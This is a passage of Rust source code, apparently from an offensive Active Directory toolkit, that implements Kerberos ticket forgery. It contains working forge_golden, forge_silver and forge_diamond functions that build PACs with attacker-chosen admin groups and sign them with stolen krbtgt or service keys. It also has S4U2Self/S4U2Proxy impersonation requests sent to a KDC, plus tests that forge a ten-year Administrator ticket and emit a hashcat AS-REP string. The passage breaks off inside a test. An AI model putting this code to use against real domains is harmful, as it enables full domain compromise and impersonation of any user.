    let if_entry = seq(&[&ctx(0, &integer(1)), &ctx(1, &tlv(0x04, &pac_seq))]);
    seq(&[&if_entry])
}

fn transited_encoding() -> Vec<u8> {
    seq(&[&ctx(0, &integer(0)), &ctx(1, &tlv(0x04, &[]))])
}

pub struct EncTicketParams {
    pub session_key: Vec<u8>,
    pub session_etype: i64,
    pub crealm: String,
    pub cname: String,
    pub authtime: i64,
    pub starttime: i64,
    pub endtime: i64,
    pub renewtill: i64,
    pub pac: Option<Vec<u8>>,
    pub flags: u32,
}

pub fn build_enc_ticket_part(p: &EncTicketParams) -> Vec<u8> {
    let mut parts: Vec<Vec<u8>> = Vec::new();
    parts.push(ctx(0, &bit_string_flags(p.flags)));
    parts.push(ctx(1, &enc_key(p.session_etype, &p.session_key)));
    parts.push(ctx(2, &general_string(&p.crealm.to_uppercase())));
    parts.push(ctx(3, &principal_name(1, &[&p.cname])));
    parts.push(ctx(4, &transited_encoding()));
    parts.push(ctx(5, &generalized_time_der(p.authtime)));
    parts.push(ctx(6, &generalized_time_der(p.starttime)));
    parts.push(ctx(7, &generalized_time_der(p.endtime)));
    parts.push(ctx(8, &generalized_time_der(p.renewtill)));
    if let Some(pac) = &p.pac {
        parts.push(ctx(10, &pac_auth_data(pac)));
    }
    let refs: Vec<&[u8]> = parts.iter().map(|x| x.as_slice()).collect();
    // EncTicketPart ::= [APPLICATION 3] SEQUENCE
    tlv(0x63, &seq(&refs))
}

pub fn build_ticket(
    realm: &str,
    sname_type: i64,
    sname_parts: &[&str],
    etype: i64,
    kvno: i64,
    cipher: &[u8],
) -> Vec<u8> {
    let enc_data = seq(&[
        &ctx(0, &integer(etype)),
        &ctx(1, &integer(kvno)),
        &ctx(2, &tlv(0x04, cipher)),
    ]);
    let parts: Vec<Vec<u8>> = vec![
        ctx(0, &integer(5)),
        ctx(1, &general_string(&realm.to_uppercase())),
        ctx(2, &principal_name(sname_type, sname_parts)),
        ctx(3, &enc_data),
    ];
    let refs: Vec<&[u8]> = parts.iter().map(|x| x.as_slice()).collect();
    tlv(0x61, &seq(&refs)) // Ticket ::= [APPLICATION 1]
}

pub fn build_krb_cred(
    ticket: &[u8],
    session_key: &[u8],
    session_etype: i64,
    realm: &str,
    client_name: &str,
    sname_type: i64,
    sname_parts: &[&str],
    authtime: i64,
    starttime: i64,
    endtime: i64,
    renewtill: i64,
    flags: u32,
) -> Vec<u8> {
    let cred_info = seq(&[
        &ctx(0, &enc_key(session_etype, session_key)),
        &ctx(1, &general_string(&realm.to_uppercase())),
        &ctx(2, &principal_name(1, &[client_name])),
        &ctx(3, &bit_string_flags(flags)),
        &ctx(4, &generalized_time_der(authtime)),
        &ctx(5, &generalized_time_der(starttime)),
        &ctx(6, &generalized_time_der(endtime)),
        &ctx(7, &generalized_time_der(renewtill)),
        &ctx(8, &general_string(&realm.to_uppercase())),
        &ctx(9, &principal_name(sname_type, sname_parts)),
    ]);
    let enc_cred_part = tlv(0x7D, &seq(&[&ctx(0, &seq(&[&cred_info]))])); // APPLICATION 29
    let enc_data = seq(&[&ctx(0, &integer(0)), &ctx(2, &tlv(0x04, &enc_cred_part))]);
    let parts: Vec<Vec<u8>> = vec![
        ctx(0, &integer(5)),
        ctx(1, &integer(22)),
        ctx(2, &seq(&[ticket])),
        ctx(3, &enc_data),
    ];
    let refs: Vec<&[u8]> = parts.iter().map(|x| x.as_slice()).collect();
    tlv(0x76, &seq(&refs)) // KRB-CRED ::= [APPLICATION 22]
}

fn random_bytes(n: usize) -> Vec<u8> {
    pseudo_bytes(n)
}

pub fn forge_golden(
    user: &str,
    realm_fqdn: &str,
    domain_sid: &str,
    rid: u32,
    groups: &[u32],
    krbtgt_key: &[u8],
    etype: i64,
    kvno: i64,
    validity_days: i64,
) -> Result<Vec<u8>> {
    let now = crate::pac::now_unix();
    let end = now + validity_days * 86400;
    let netbios = realm_fqdn.split('.').next().unwrap_or(realm_fqdn).to_uppercase();
    let params = crate::pac::PacParams::synthetic(user, &netbios, realm_fqdn, domain_sid, rid, groups.to_vec(), now);
    let mut built = crate::pac::build_pac(&params, etype).ok_or_else(|| anyhow!("PAC build failed"))?;
    crate::pac::complete_signatures(&mut built.data, built.server_sig_offset, built.kdc_sig_offset, krbtgt_key, etype);
    let session_key = random_bytes(if etype == 18 { 32 } else { 16 });
    let flags = ticket_flags_value(&[TKT_FORWARDABLE, TKT_RENEWABLE, TKT_INITIAL, TKT_PRE_AUTHENT]);
    let enc_part = build_enc_ticket_part(&EncTicketParams {
        session_key: session_key.clone(),
        session_etype: etype,
        crealm: realm_fqdn.to_uppercase(),
        cname: user.to_string(),
        authtime: now,
        starttime: now,
        endtime: end,
        renewtill: end,
        pac: Some(built.data),
        flags,
    });
    let cipher = krb_encrypt(krbtgt_key, etype, 2, &enc_part);
    let sname_parts = ["krbtgt", &realm_fqdn.to_lowercase()];
    let ticket = build_ticket(realm_fqdn, 2, &sname_parts, etype, kvno, &cipher);
    Ok(build_krb_cred(
        &ticket,
        &session_key,
        etype,
        realm_fqdn,
        user,
        2,
        &sname_parts,
        now,
        now,
        end,
        end,
        flags,
    ))
}

pub fn forge_silver(
    user: &str,
    realm_fqdn: &str,
    domain_sid: &str,
    rid: u32,
    groups: &[u32],
    svc_key: &[u8],
    etype: i64,
    spn: &str,
    kvno: i64,
    validity_days: i64,
) -> Result<Vec<u8>> {
    let now = crate::pac::now_unix();
    let end = now + validity_days * 86400;
    let netbios = realm_fqdn.split('.').next().unwrap_or(realm_fqdn).to_uppercase();
    let params = crate::pac::PacParams::synthetic(user, &netbios, realm_fqdn, domain_sid, rid, groups.to_vec(), now);
    let mut built = crate::pac::build_pac(&params, etype).ok_or_else(|| anyhow!("PAC build failed"))?;
    crate::pac::complete_signatures(&mut built.data, built.server_sig_offset, built.kdc_sig_offset, svc_key, etype);
    let session_key = random_bytes(if etype == 18 { 32 } else { 16 });
    let flags = ticket_flags_value(&[TKT_FORWARDABLE, TKT_RENEWABLE, TKT_PRE_AUTHENT]);
    let enc_part = build_enc_ticket_part(&EncTicketParams {
        session_key: session_key.clone(),
        session_etype: etype,
        crealm: realm_fqdn.to_uppercase(),
        cname: user.to_string(),
        authtime: now,
        starttime: now,
        endtime: end,
        renewtill: end,
        pac: Some(built.data),
        flags,
    });
    let cipher = krb_encrypt(svc_key, etype, 2, &enc_part);
    let parts: Vec<&str> = spn.splitn(2, '/').collect();
    if parts.len() < 2 {
        bail!("SPN must be service/host");
    }
    let sname_parts = [parts[0], parts[1]];
    let ticket = build_ticket(realm_fqdn, 2, &sname_parts, etype, kvno, &cipher);
    Ok(build_krb_cred(
        &ticket,
        &session_key,
        etype,
        realm_fqdn,
        user,
        2,
        &sname_parts,
        now,
        now,
        end,
        end,
        flags,
    ))
}

// ---------- parsing helpers for Diamond ----------

fn children(data: &[u8], range: std::ops::Range<usize>) -> Vec<(u8, usize, usize)> {
    let mut out = Vec::new();
    let mut p = range.start;
    while p < range.end {
        match read_tlv(data, &mut p) {
            Some((tag, vs, vl)) => out.push((tag, vs, vl)),
            None => break,
        }
    }
    out
}

fn seq_range(data: &[u8], vs: usize, _vl: usize) -> std::ops::Range<usize> {
    let mut p = vs;
    if let Some((_t, s2, l2)) = read_tlv(data, &mut p) {
        s2..s2 + l2
    } else {
        vs..vs
    }
}

fn ctx_string(data: &[u8], range: std::ops::Range<usize>, tag: u8) -> Option<String> {
    let (vs, vl) = find_ctx(data, range, tag)?;
    let mut p = vs;
    let (_t, s2, l2) = read_tlv(data, &mut p)?;
    Some(String::from_utf8_lossy(&data[s2..s2 + l2]).to_string())
}

fn ctx_int(data: &[u8], range: std::ops::Range<usize>, tag: u8) -> Option<i64> {
    let (vs, vl) = find_ctx(data, range, tag)?;
    parse_int(&data[vs..vs + vl])
}

fn ctx_octet(data: &[u8], range: std::ops::Range<usize>, tag: u8) -> Option<Vec<u8>> {
    let (vs, vl) = find_ctx(data, range, tag)?;
    let mut p = vs;
    let (_t, s2, l2) = read_tlv(data, &mut p)?;
    Some(data[s2..s2 + l2].to_vec())
}

fn generalized_to_unix(s: &str) -> i64 {
    let num = |r: std::ops::Range<usize>| s.get(r).and_then(|x| x.parse::<i64>().ok()).unwrap_or(0);
    let (y, mo, d) = (num(0..4), num(4..6) as u32, num(6..8) as u32);
    let (h, mi, se) = (num(8..10), num(10..12), num(12..14));
    days_from_civil2(y, mo, d) * 86400 + h * 3600 + mi * 60 + se
}

fn days_from_civil2(y: i64, m: u32, d: u32) -> i64 {
    let y = if m <= 2 { y - 1 } else { y };
    let era = if y >= 0 { y } else { y - 399 } / 400;
    let yoe = (y - era * 400) as u64;
    let mp = if m > 2 { m - 3 } else { m + 9 } as u64;
    let doy = (153 * mp + 2) / 5 + d as u64 - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    era * 146097 + doe as i64 - 719468
}

fn principal_parts(data: &[u8], range: std::ops::Range<usize>) -> (i64, Vec<String>) {
    // range = content of PrincipalName SEQUENCE
    let ty = find_ctx(data, range.clone(), 0)
        .and_then(|(vs, vl)| parse_int(&data[vs..vs + vl]))
        .unwrap_or(1);
    let mut names = Vec::new();
    if let Some((vs, vl)) = find_ctx(data, range, 1) {
        let inner = seq_range(data, vs, vl);
        // inner overlaps the SEQUENCE wrapper; children of the SEQUENCE value:
        for (_t, s2, l2) in children(data, inner.clone()) {
            if _t == 0x1B {
                names.push(String::from_utf8_lossy(&data[s2..s2 + l2]).to_string());
            }
        }
        if names.is_empty() {
            // SEQUENCE content may start with first string directly
            let mut p = vs;
            while let Some((t, s2, l2)) = read_tlv(data, &mut p) {
                if t == 0x1B {
                    names.push(String::from_utf8_lossy(&data[s2..s2 + l2]).to_string());
                }
                if p >= vs + vl {
                    break;
                }
            }
        }
    }
    (ty, names)
}

struct ParsedTicket {
    realm: String,
    sname_type: i64,
    sname_parts: Vec<String>,
    etype: i64,
    kvno: i64,
    cipher: Vec<u8>,
}

fn parse_ticket(der: &[u8]) -> Option<ParsedTicket> {
    let mut p = 0;
    let (_app, vs, vl) = read_tlv(der, &mut p)?;
    let range = seq_range(der, vs, vl);
    let realm = ctx_string(der, range.clone(), 1)?;
    let (st, sp) = {
        let (sv, sl) = find_ctx(der, range.clone(), 2)?;
        let inner = seq_range(der, sv, sl);
        principal_parts(der, inner)
    };
    let (es, el) = find_ctx(der, range.clone(), 3)?;
    let enc_range = seq_range(der, es, el);
    let etype = ctx_int(der, enc_range.clone(), 0)?;
    let kvno = ctx_int(der, enc_range.clone(), 1).unwrap_or(0);
    let cipher = ctx_octet(der, enc_range, 2)?;
    Some(ParsedTicket { realm, sname_type: st, sname_parts: sp, etype, kvno, cipher })
}

pub struct ParsedEncPart {
    pub flags: u32,
    pub session_etype: i64,
    pub session_key: Vec<u8>,
    pub crealm: String,
    pub cname: String,
    pub authtime: i64,
    pub starttime: i64,
    pub endtime: i64,
    pub renewtill: i64,
    pub pac: Option<Vec<u8>>,
}

pub fn parse_enc_ticket_part(der: &[u8]) -> Option<ParsedEncPart> {
    let mut p = 0;
    let (_app, vs, vl) = read_tlv(der, &mut p)?;
    let range = seq_range(der, vs, vl);
    let flags = {
        let (fs, _fl) = find_ctx(der, range.clone(), 0)?;
        let mut q = fs;
        let (_t, s2, l2) = read_tlv(der, &mut q)?;
        let content = &der[s2..s2 + l2];
        if content.len() >= 5 {
            u32::from_be_bytes([content[1], content[2], content[3], content[4]])
        } else {
            0
        }
    };
    let (session_etype, session_key) = {
        let (ks, kl) = find_ctx(der, range.clone(), 1)?;
        let kr = seq_range(der, ks, kl);
        (
            ctx_int(der, kr.clone(), 0).unwrap_or(23),
            ctx_octet(der, kr, 1)?,
        )
    };
    let crealm = ctx_string(der, range.clone(), 2)?;
    let cname = {
        let (cs, cl) = find_ctx(der, range.clone(), 3)?;
        let inner = seq_range(der, cs, cl);
        let (_ty, parts) = principal_parts(der, inner);
        parts.into_iter().next().unwrap_or_default()
    };
    let time_of = |tag: u8| -> i64 {
        ctx_string(der, range.clone(), tag).map(|s| generalized_to_unix(&s)).unwrap_or(0)
    };
    let pac = find_ctx(der, range.clone(), 10).and_then(|(avs, avl)| extract_pac(der, avs..avs + avl));
    Some(ParsedEncPart {
        flags,
        session_etype,
        session_key,
        crealm,
        cname,
        authtime: time_of(5),
        starttime: time_of(6),
        endtime: time_of(7),
        renewtill: time_of(8),
        pac,
    })
}

fn extract_pac(data: &[u8], authdata_range: std::ops::Range<usize>) -> Option<Vec<u8>> {
    // ctx[10] content = AuthorizationData SEQUENCE TLV.
    let inner = seq_range(data, authdata_range.start, authdata_range.end - authdata_range.start);
    // first AD entry SEQUENCE
    let mut p = inner.start;
    let (_t, es, el) = read_tlv(data, &mut p)?;
    let entry_range = es..es + el;
    // ctx[1] octet string -> inner SEQUENCE of AD entries
    let inner_bytes = ctx_octet(data, entry_range, 1)?;
    // parse inner_bytes: SEQUENCE { SEQUENCE { ctx0 int128, ctx1 octet(pac) } }
    let mut q = 0;
    let (_t2, vs2, _l2) = read_tlv(&inner_bytes, &mut q)?;
    let first_range = seq_range(&inner_bytes, vs2, 0);
    let _ = first_range;
    // children of the inner sequence value
    let mut r = vs2;
    let (_t3, es3, el3) = read_tlv(&inner_bytes, &mut r)?;
    ctx_octet(&inner_bytes, es3..es3 + el3, 1)
}

fn extract_ticket_from_kirbi(der: &[u8]) -> Option<Vec<u8>> {
    let mut p = 0;
    let (_app, vs, vl) = read_tlv(der, &mut p)?;
    let range = seq_range(der, vs, vl);
    let (ts, tl) = find_ctx(der, range.clone(), 2)?; // tickets SEQUENCE OF
    let inner = seq_range(der, ts, tl);
    let mut q = inner.start;
    let (_t, _s2, _l2) = read_tlv(der, &mut q)?;
    // ticket TLV starts at q - header; recompute start:
    let start = {
        let mut s2 = inner.start;
        let mut hdr = 1usize;
        if s2 < der.len() && der[s2] & 0x1F == 0x1F {
            hdr += 1;
        }
        // length bytes
        let len_byte = der[s2 + hdr];
        hdr += if len_byte & 0x80 == 0 { 1 } else { 1 + (len_byte & 0x7F) as usize };
        let _ = &mut s2;
        inner.start
    };
    let _ = start;
    // simpler: first element begins at inner.start
    let mut r = inner.start;
    let (_tag, _vs, vl2) = read_tlv(der, &mut r)?;
    Some(der[inner.start..r].to_vec())
}

/// Diamond ticket: modify a genuine TGT's PAC (merge groups), re-sign with
/// the krbtgt key. Input may be KRB-CRED (.kirbi) or a bare Ticket.
pub fn forge_diamond(input: &[u8], krbtgt_key: &[u8], add_groups: &[u32]) -> Result<Vec<u8>> {
    let is_kirbi = input.first() == Some(&0x76);
    let ticket_der = if is_kirbi {
        extract_ticket_from_kirbi(input).ok_or_else(|| anyhow!("no ticket in KRB-CRED"))?
    } else {
        input.to_vec()
    };
    let ticket = parse_ticket(&ticket_der).ok_or_else(|| anyhow!("cannot parse ticket"))?;
    let want_len = if ticket.etype == 18 { 32 } else { 16 };
    if krbtgt_key.len() != want_len {
        bail!("krbtgt key is {} bytes but ticket etype {} needs {}", krbtgt_key.len(), ticket.etype, want_len);
    }
    let plain = krb_decrypt(krbtgt_key, ticket.etype, 2, &ticket.cipher)
        .ok_or_else(|| anyhow!("ticket decrypt failed - wrong krbtgt key?"))?;
    let part = parse_enc_ticket_part(&plain).ok_or_else(|| anyhow!("cannot parse EncTicketPart"))?;
    let pac_bytes = part.pac.clone().ok_or_else(|| anyhow!("ticket has no PAC"))?;
    let logon = crate::pac::extract_logon_info(&pac_bytes)
        .and_then(crate::pac::parse_logon_info)
        .ok_or_else(|| anyhow!("cannot parse PAC LOGON_INFO"))?;

    // Merge groups: originals first, then requested additions.
    let mut merged = logon.group_rids.clone();
    for g in add_groups {
        if !merged.contains(g) {
            merged.push(*g);
        }
    }

    let netbios = part.crealm.split('.').next().unwrap_or(&part.crealm).to_uppercase();
    let mut params = crate::pac::PacParams::synthetic(
        &logon.user_name,
        &netbios,
        &part.crealm.to_lowercase(),
        &logon.domain_sid,
        logon.user_rid,
        merged,
        part.authtime,
    );
    params.primary_group_rid = logon.primary_group_rid;
    params.group_attrs = logon.group_attrs.clone();
    params.extra_sids = logon.extra_sids.clone();
    params.user_account_control = logon.user_account_control;
    params.full_name = logon.full_name.clone();
    params.logon_script = logon.logon_script.clone();
    params.profile_path = logon.profile_path.clone();
    params.home_directory = logon.home_directory.clone();
    params.home_directory_drive = logon.home_directory_drive.clone();
    params.logon_server = logon.logon_server.clone();
    params.logon_count = logon.logon_count;
    params.bad_password_count = logon.bad_password_count;
    params.logoff_time_raw = logon.logoff_raw;
    params.kickoff_time_raw = logon.kickoff_raw;
    params.pwd_last_set_raw = logon.pwd_last_set_raw;
    params.pwd_can_change_raw = logon.pwd_can_change_raw;
    params.pwd_must_change_raw = logon.pwd_must_change_raw;

    let mut built = crate::pac::build_pac(&params, ticket.etype).ok_or_else(|| anyhow!("PAC rebuild failed"))?;
    crate::pac::complete_signatures(&mut built.data, built.server_sig_offset, built.kdc_sig_offset, krbtgt_key, ticket.etype);

    let enc_part = build_enc_ticket_part(&EncTicketParams {
        session_key: part.session_key.clone(),
        session_etype: part.session_etype,
        crealm: part.crealm.clone(),
        cname: part.cname.clone(),
        authtime: part.authtime,
        starttime: part.starttime,
        endtime: part.endtime,
        renewtill: part.renewtill,
        pac: Some(built.data),
        flags: part.flags,
    });
    let cipher = krb_encrypt(krbtgt_key, ticket.etype, 2, &enc_part);
    let sname_refs: Vec<&str> = ticket.sname_parts.iter().map(|s| s.as_str()).collect();
    let new_ticket = build_ticket(&ticket.realm, ticket.sname_type, &sname_refs, ticket.etype, ticket.kvno, &cipher);
    if is_kirbi {
        Ok(build_krb_cred(
            &new_ticket,
            &part.session_key,
            part.session_etype,
            &part.crealm,
            &part.cname,
            ticket.sname_type,
            &sname_refs,
            part.authtime,
            part.starttime,
            part.endtime,
            part.renewtill,
            part.flags,
        ))
    } else {
        Ok(new_ticket)
    }
}

// ---------- S4U (protocol transition / constrained delegation / RBCD) ----------

pub const KDCOPT_FORWARDABLE: u32 = 0x4000_0000;
pub const KDCOPT_RENEWABLE: u32 = 0x0080_0000;
pub const KDCOPT_CANONICALIZE: u32 = 0x0001_0000;
pub const KDCOPT_CNAME_IN_ADDL_TKT: u32 = 0x0002_0000;

fn kdc_options_der(options: u32) -> Vec<u8> {
    // BIT STRING: unused-bits byte 0 + 4 big-endian bytes (upstream style).
    let mut content = vec![0u8];
    content.extend_from_slice(&options.to_be_bytes());
    tlv(0x03, &content)
}

/// PA-FOR-USER (type 129) for S4U2Self, per upstream Request-ServiceTicket:
/// checksumData = LE32(NT_ENTERPRISE=10) || user || realm || "Kerberos",
/// checksum = RC4 Kerberos checksum (usage 17) keyed with the TGT session key.
pub fn pa_for_user(session_key: &[u8], impersonate: &str, realm: &str) -> Vec<u8> {
    let realm_u = realm.to_uppercase();
    let mut data = Vec::new();
    data.extend_from_slice(&10i32.to_le_bytes());
    data.extend_from_slice(impersonate.as_bytes());
    data.extend_from_slice(realm_u.as_bytes());
    data.extend_from_slice(b"Kerberos");
    let derived = bloodyad::ntlm::hmac_md5(session_key, &17u32.to_le_bytes());
    let checksum = bloodyad::ntlm::hmac_md5(&derived, &data);
    let cksum = seq(&[&ctx(0, &integer(-138)), &ctx(1, &tlv(0x04, &checksum))]);
    let content = seq(&[
        &ctx(0, &principal_name(10, &[impersonate])),
        &ctx(1, &general_string(&realm_u)),
        &ctx(2, &cksum),
        &ctx(3, &general_string("Kerberos")),
    ]);
    pa_data(129, &content)
}

/// PA-PAC-OPTIONS (type 167) with the RBCD flag (0x10000000).
pub fn pa_pac_options_rbcd() -> Vec<u8> {
    let flags = tlv(0x03, &[0x00, 0x10, 0x00, 0x00, 0x00]);
    let content = seq(&[&ctx(0, &flags)]);
    pa_data(167, &content)
}

fn build_tgs_req_ext(
    tgt: &[u8],
    session_key: &[u8],
    session_etype: i64,
    user: &str,
    realm: &str,
    sname_type: i64,
    sname_parts: &[&str],
    till_unix: i64,
    extra_padata: &[Vec<u8>],
    kdc_options: u32,
    additional_ticket: Option<&[u8]>,
) -> Vec<u8> {
    let ap_req = build_ap_req(tgt, session_key, session_etype, user, realm, 7);
    let mut padata_items: Vec<Vec<u8>> = vec![pa_data(1, &ap_req)];
    padata_items.extend(extra_padata.iter().cloned());
    let padata = tlv(0x30, &padata_items.concat());

    // KDC-REQ-BODY with explicit options + optional additional-tickets [11].
    let mut body_parts: Vec<Vec<u8>> = Vec::new();
    body_parts.push(ctx(0, &kdc_options_der(kdc_options)));
    body_parts.push(ctx(2, &general_string(&realm.to_uppercase())));
    body_parts.push(ctx(3, &principal_name(sname_type, sname_parts)));
    body_parts.push(ctx(5, &generalized_time_der(till_unix)));
    body_parts.push(ctx(7, &integer(0x1234_5678)));
    let etypes = [integer(23), integer(18), integer(17)].concat();
    body_parts.push(ctx(8, &tlv(0x30, &etypes)));
    if let Some(t) = additional_ticket {
        body_parts.push(ctx(11, &tlv(0x30, t)));
    }
    let brefs: Vec<&[u8]> = body_parts.iter().map(|p| p.as_slice()).collect();
    let body = seq(&brefs);

    let top: Vec<Vec<u8>> = vec![
        ctx(1, &integer(5)),
        ctx(2, &integer(12)),
        ctx(3, &padata),
        ctx(4, &body),
    ];
    let refs: Vec<&[u8]> = top.iter().map(|p| p.as_slice()).collect();
    tlv(0x6C, &seq(&refs))
}

fn session_key_from_enc_part(cipher: &[u8], key: &[u8], etype: i64, usage: u32) -> Result<(Vec<u8>, i64)> {
    let plain = krb_decrypt(key, etype, usage, cipher)
        .ok_or_else(|| anyhow!("cannot decrypt EncKDCRepPart"))?;
    parse_enc_kdc_rep_part(&plain)
}

pub struct ServiceTicket {
    pub ticket_der: Vec<u8>,
    pub session_key: Vec<u8>,
    pub session_etype: i64,
    pub rep: KrbRep,
}

fn request_ticket(req: &[u8], host: &str, tgt_session_key: &[u8], tgt_session_etype: i64) -> Result<ServiceTicket> {
    let resp = udp_exchange(host, 88, req).or_else(|_| tcp_exchange(host, 88, req))?;
    let rep = parse_kdc_rep(&resp).ok_or_else(|| anyhow!("cannot parse KDC-REP"))?;
    let (session_key, session_etype) = session_key_from_enc_part(&rep.cipher, tgt_session_key, tgt_session_etype, 4)?;
    let ticket_der = extract_ticket(&resp).ok_or_else(|| anyhow!("no ticket in KDC-REP"))?;
    Ok(ServiceTicket { ticket_der, session_key, session_etype, rep })
}

/// S4U2Self: protocol-transition ticket for `impersonate` from the service
/// account whose TGT/session we hold. Returns (kirbi, evidence_ticket_der).
pub fn s4u2self(
    host: &str,
    tgt: &Tgt,
    user: &str,
    realm: &str,
    impersonate: &str,
    service_account: &str,
) -> Result<Vec<u8>> {
    let pa = pa_for_user(&tgt.session_key, impersonate, realm);
    let opts = KDCOPT_FORWARDABLE | KDCOPT_RENEWABLE | KDCOPT_CANONICALIZE;
    let req = build_tgs_req_ext(
        &tgt.ticket,
        &tgt.session_key,
        tgt.session_etype,
        user,
        realm,
        0, // NT-UNKNOWN: ticket to self
        &[service_account],
        till_10h(),
        &[pa],
        opts,
        None,
    );
    let st = request_ticket(&req, host, &tgt.session_key, tgt.session_etype)?;
    let now = crate::pac::now_unix();
    Ok(build_krb_cred(
        &st.ticket_der,
        &st.session_key,
        st.session_etype,
        realm,
        impersonate,
        0,
        &[service_account],
        now,
        now,
        now + 10 * 3600,
        now + 10 * 3600,
        ticket_flags_value(&[TKT_FORWARDABLE, TKT_RENEWABLE, TKT_PRE_AUTHENT]),
    ))
}

/// S4U2Proxy: forward an S4U2Self (evidence) ticket to a target SPN.
/// `evidence_ticket` is raw Ticket DER (extracted from a .kirbi if needed).
/// Returns KRB-CRED bytes for the resulting service ticket.
pub fn s4u2proxy(
    host: &str,
    tgt: &Tgt,
    user: &str,
    realm: &str,
    impersonate: &str,
    target_spn: &str,
    evidence_ticket: &[u8],
    rbcd: bool,
) -> Result<Vec<u8>> {
    let mut extra: Vec<Vec<u8>> = Vec::new();
    if rbcd {
        extra.push(pa_pac_options_rbcd());
    }
    let opts = KDCOPT_FORWARDABLE | KDCOPT_RENEWABLE | KDCOPT_CANONICALIZE | KDCOPT_CNAME_IN_ADDL_TKT;
    let spn_parts: Vec<&str> = target_spn.split('/').collect();
    if spn_parts.len() < 2 {
        bail!("target SPN must be service/host");
    }
    let req = build_tgs_req_ext(
        &tgt.ticket,
        &tgt.session_key,
        tgt.session_etype,
        user,
        realm,
        2,
        &spn_parts,
        till_10h(),
        &extra,
        opts,
        Some(evidence_ticket),
    );
    let st = request_ticket(&req, host, &tgt.session_key, tgt.session_etype)?;
    let now = crate::pac::now_unix();
    Ok(build_krb_cred(
        &st.ticket_der,
        &st.session_key,
        st.session_etype,
        realm,
        impersonate,
        2,
        &spn_parts,
        now,
        now,
        now + 10 * 3600,
        now + 10 * 3600,
        ticket_flags_value(&[TKT_FORWARDABLE, TKT_RENEWABLE, TKT_PRE_AUTHENT]),
    ))
}

/// Extract raw Ticket DER from KRB-CRED bytes (forevidence tickets).
pub fn ticket_from_kirbi(kirbi: &[u8]) -> Result<Vec<u8>> {
    if kirbi.first() == Some(&0x76) {
        extract_ticket_from_kirbi(kirbi).ok_or_else(|| anyhow!("no ticket in KRB-CRED"))
    } else {
        Ok(kirbi.to_vec())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn der_basics() {
        assert_eq!(integer(0), vec![0x02, 0x01, 0x00]);
        assert_eq!(integer(5), vec![0x02, 0x01, 0x05]);
        assert_eq!(integer(128), vec![0x02, 0x02, 0x00, 0x80]);
        let _ = generalized_time_der(1_638_308_922);
    }

    #[test]
    fn rc4_hmac_roundtrip() {
        let key = [0x11u8; 16];
        let ct = rc4_hmac_encrypt(&key, 1, b"hello kerberos");
        assert_eq!(ct.len(), 16 + 8 + b"hello kerberos".len());
        let pt = rc4_hmac_decrypt(&key, 1, &ct).unwrap();
        assert_eq!(pt, b"hello kerberos");
        assert!(rc4_hmac_decrypt(&key, 2, &ct).is_none());
    }

    #[test]
    fn as_req_structure() {
        let req = build_as_req("alice", "LAB.LOCAL", None, till_10h());
        assert_eq!(req[0], 0x6A); // AS-REQ application tag
        let req2 = build_as_req("alice", "LAB.LOCAL", Some((&[0x22u8; 16][..], 23)), till_10h());
        assert_eq!(req2[0], 0x6A);
        assert!(req2.len() > req.len());
    }

    #[test]
    fn rep_roundtrip() {
        // Build a synthetic AS-REP and parse it back.
        let cipher = vec![0xAAu8; 32];
        let enc_part = seq(&[&ctx(0, &integer(23)), &ctx(2, &tlv(0x04, &cipher))]);
        let ticket_inner = seq(&[
            &ctx(0, &integer(5)),
            &ctx(1, &general_string("LAB.LOCAL")),
            &ctx(2, &principal_name(2, &["krbtgt", "LAB.LOCAL"])),
            &ctx(3, &enc_part),
        ]);
        let ticket = tlv(0x61, &ticket_inner);
        let sname = principal_name(2, &["cifs", "host.lab.local"]);
        let mut parts: Vec<Vec<u8>> = Vec::new();
        parts.push(ctx(1, &integer(5)));
        parts.push(ctx(2, &integer(11)));
        parts.push(ctx(4, &general_string("LAB.LOCAL")));
        parts.push(ctx(5, &principal_name(1, &["alice"])));
        parts.push(ctx(6, &sname));
        parts.push(ctx(7, &ticket));
        parts.push(ctx(8, &enc_part));
        let refs: Vec<&[u8]> = parts.iter().map(|p| p.as_slice()).collect();
        let rep = tlv(0x6B, &seq(&refs));
        let parsed = parse_kdc_rep(&rep).unwrap();
        assert_eq!(parsed.etype, 23);
        assert_eq!(parsed.cipher, cipher);
        let h = asrep_hashcat("alice", "LAB.LOCAL", &parsed);
        assert!(h.starts_with("$krb5asrep$23$alice@LAB.LOCAL:"));
        let t = extract_ticket(&rep).unwrap();
        assert_eq!(t[0], 0x61);
    }

    #[test]
    fn golden_roundtrip() {
        let key = [0x42u8; 16];
        let kirbi = forge_golden(
            "Administrator",
            "lab.local",
            "S-1-5-21-100-200-300",
            500,
            &[512, 513],
            &key,
            23,
            2,
            3650,
        )
        .unwrap();
        assert_eq!(kirbi[0], 0x76); // KRB-CRED application tag
        let ticket_der = extract_ticket_from_kirbi(&kirbi).unwrap();
        let ticket = parse_ticket(&ticket_der).unwrap();
        assert_eq!(ticket.realm, "LAB.LOCAL");
        assert_eq!(ticket.sname_parts, vec!["krbtgt".to_string(), "lab.local".to_string()]);
        let plain = rc4_hmac_decrypt(&key, 2, &ticket.cipher).expect("ticket decrypts with krbtgt key");
        let part = parse_enc_ticket_part(&plain).unwrap();
        assert_eq!(part.cname, "Administrator");
        assert_eq!(part.session_key.len(), 16);
        let pac = part.pac.expect("PAC present");
        // PAC signatures verify
        let li = crate::pac::extract_logon_info(&pac).unwrap();
        let parsed = crate::pac::parse_logon_info(li).unwrap();
        assert_eq!(parsed.user_name, "Administrator");
        assert_eq!(parsed.group_rids, vec![512, 513]);
        // verify signatures recompute
        let count = u32::from_le_bytes(pac[0..4].try_into().unwrap()) as usize;
        let mut server_off = 0;
        let mut kdc_off = 0;
        for i in 0..count {
            let o = 8 + i * 16;
            let t = u32::from_le_bytes(pac[o..o + 4].try_into().unwrap());
            let off = u64::from_le_bytes(pac[o + 8..o + 16].try_into().unwrap()) as usize;
            if t == crate::pac::PAC_SERVER_CHECKSUM {
                server_off = off + 4;
            }
            if t == crate::pac::PAC_PRIVSVR_CHECKSUM {
                kdc_off = off + 4;
            }
        }
        let mut copy = pac.clone();
        for i in 0..16 {
            copy[server_off + i] = 0;
            copy[kdc_off + i] = 0;
        }
        assert_eq!(&pac[server_off..server_off + 16], &crate::pac::pac_checksum(&key, &copy, 23)[..]);
        let server_sig: Vec<u8> = pac[server_off..server_off + 16].to_vec();
        assert_eq!(&pac[kdc_off..kdc_off + 16], &crate::pac::pac_checksum(&key, &server_sig, 23)[..]);
    }

    #[test]
    fn diamond_merges_groups() {
        let key = [0x43u8; 16];
